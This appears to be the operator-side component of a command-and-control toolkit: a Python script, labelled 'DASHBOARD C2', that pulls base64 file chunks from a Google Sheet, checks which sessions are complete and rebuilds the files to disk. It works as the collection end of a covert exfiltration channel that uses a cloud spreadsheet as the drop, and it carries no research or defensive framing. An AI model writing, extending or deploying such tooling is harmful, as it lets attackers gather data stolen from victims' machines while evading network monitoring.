import os
import base64
import gspread
from collections import defaultdict

SERVICE_ACCOUNT_FILE = "service_account.json"
SHEET_ID = "1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U"
OUTPUT_DIR = "reconstructed"


def load_rows_from_google_sheet():
    gc = gspread.service_account(filename=SERVICE_ACCOUNT_FILE)
    sh = gc.open_by_key(SHEET_ID)
    worksheet = sh.sheet1

    sheet_rows = worksheet.get_all_records()
    rows = []

    for row in sheet_rows:
        try:
            rows.append({
                "timestamp": row["Timestamp"],
                "session_id": row["Session_ID"],
                "chunk_index": int(row["Chunk_Index"]),
                "total_chunks": int(row["Total_Chunks"]),
                "payload": row["Payload"],
            })
        except Exception as e:
            print(f"[!] Ligne ignorée : {row} | erreur : {e}")

    return rows


def group_by_session(rows):
    grouped = defaultdict(list)

    for row in rows:
        grouped[row["session_id"]].append(row)

    return grouped


def is_complete(chunks):
    if not chunks:
        return False, "aucun chunk"

    total_chunks = chunks[0]["total_chunks"]
    received_indexes = {chunk["chunk_index"] for chunk in chunks}
    expected_indexes = set(range(total_chunks))

    if received_indexes != expected_indexes:
        missing = sorted(expected_indexes - received_indexes)
        return False, f"chunks manquants : {missing}"

    return True, "complet"


def reconstruct_file(session_id, chunks):
    os.makedirs(OUTPUT_DIR, exist_ok=True)

    sorted_chunks = sorted(chunks, key=lambda x: x["chunk_index"])
    full_payload = "".join(chunk["payload"] for chunk in sorted_chunks)

    try:
        file_content = base64.b64decode(full_payload)
    except Exception as e:
        print(f"[!] Erreur Base64 pour {session_id} : {e}")
        return None

    output_path = os.path.join(OUTPUT_DIR, session_id)

    with open(output_path, "wb") as f:
        f.write(file_content)

    return output_path


def main():
    print("[*] Lecture depuis Google Sheets...")

    rows = load_rows_from_google_sheet()
    print(f"[*] {len(rows)} ligne(s) récupérée(s)")

    grouped = group_by_session(rows)

    print("\n=== DASHBOARD C2 ===")

    for session_id, chunks in grouped.items():
        complete, status = is_complete(chunks)
        total_chunks = chunks[0]["total_chunks"]
        received_chunks = len(chunks)

        print(f"\n[FICHIER] {session_id}")
        print(f"  - Chunks reçus : {received_chunks}/{total_chunks}")
        print(f"  - Statut : {status}")

        if complete:
            output_path = reconstruct_file(session_id, chunks)
            if output_path:
                print("  - Reconstruction : OK")
                print(f"  - Fichier créé : {output_path}")
        else:
            print("  - Reconstruction : en attente")

    print("\n[*] Fin du traitement.")


if __name__ == "__main__":
    main()